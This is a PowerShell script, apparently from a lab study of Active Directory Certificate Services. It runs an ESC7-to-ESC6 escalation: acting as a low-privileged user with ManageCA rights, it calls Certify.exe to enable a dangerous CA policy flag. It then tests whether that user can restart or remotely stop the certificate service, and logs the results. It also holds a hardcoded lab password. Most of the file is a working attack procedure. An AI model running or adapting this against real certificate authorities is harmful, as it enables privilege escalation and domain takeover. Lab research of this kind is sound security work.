<#
W3C-06-srv01-esc7-setconfig.ps1
Wave 3 block 3, ESC7 -> ESC6 pivot from Windows.

as LAB\alice (ManageCA through the toggle, no local admin on CA01):
  Certify.exe manage-ca --ca CA01.lab.local\LAB-CA01-CA --esc6
This calls ICertAdminD2::SetConfigEntry for the policy EditFlags value, which is
exactly the "ManageCA to ESC6" line in the research.

Then: try to restart the CA service as alice (expected to fail: ManageCA is a CA
ACL right, not a service-control right), and confirm the flag is visible.

Run on SRV01 as local Administrator.
#>

param(
    [string]$Mac,
    [string]$UserName = 'LAB\alice',
    [string]$Password = 'P@ssw0rd-alice',
    [string]$CA = 'CA01.lab.local\LAB-CA01-CA'
)

$ErrorActionPreference = 'Continue'
$work = 'C:\lab\w3c\esc7'
New-Item -ItemType Directory -Force -Path $work | Out-Null
$log = "$work\attack-windows-setconfig.txt"
function T { param([string]$s) $s | Tee-Object -FilePath $log -Append }

"### ESC7->ESC6 Windows transcript, $(Get-Date -Format 'dd/MM/yyyy HH:mm:ss') local" | Set-Content -Path $log -Encoding UTF8

$cred = New-Object System.Management.Automation.PSCredential(
    $UserName, (ConvertTo-SecureString $Password -AsPlainText -Force))

function Invoke-AsAlice {
    param([string]$Body, [string]$Name)
    $file = "$work\$Name.ps1"
    Set-Content -Path $file -Value $Body -Encoding ASCII
    $out = "$work\$Name.out.txt"
    Remove-Item $out -ErrorAction SilentlyContinue
    Start-Process -FilePath 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' `
        -Credential $cred -LoadUserProfile -WindowStyle Hidden -PassThru -Wait `
        -RedirectStandardOutput $out -RedirectStandardError "$work\$Name.err.txt" `
        -ArgumentList @('-NoProfile','-NonInteractive','-ExecutionPolicy','Bypass','-File',$file) | Out-Null
    if (Test-Path $out) { Get-Content $out -Raw } else { '' }
}

T ''
T "########## 1. as alice: Certify.exe manage-ca --esc6 (SetConfigEntry) ##########"
$body = @"
& C:\tools\Certify.exe manage-ca --ca $CA --esc6
'exit=' + `$LASTEXITCODE
"@
T ((Invoke-AsAlice -Body $body -Name 'alice-esc6') -split "`r?`n" | Where-Object { $_.Trim() -ne '' } | ForEach-Object { "  $_" })

T ''
T '########## 2. as alice: can ManageCA restart CertSvc? ##########'
$body2 = @"
try { Restart-Service CertSvc -Force -ErrorAction Stop; 'restart: OK' }
catch { 'restart failed: ' + `$_.Exception.Message }
"@
T ((Invoke-AsAlice -Body $body2 -Name 'alice-restart') -split "`r?`n" | Where-Object { $_.Trim() -ne '' } | ForEach-Object { "  $_" })

T ''
T '########## 3. Can alice stop the service on CA01 through SCM? ##########'
$body3 = @"
try {
  `$s = New-Object System.ServiceProcess.ServiceController('CertSvc','CA01.lab.local')
  `$s.Stop(); 'remote stop: OK'
} catch { 'remote stop failed: ' + `$_.Exception.Message }
"@
T ((Invoke-AsAlice -Body $body3 -Name 'alice-scm') -split "`r?`n" | Where-Object { $_.Trim() -ne '' } | ForEach-Object { "  $_" })

'RESULT: ESC7_SETCONFIG_DONE'
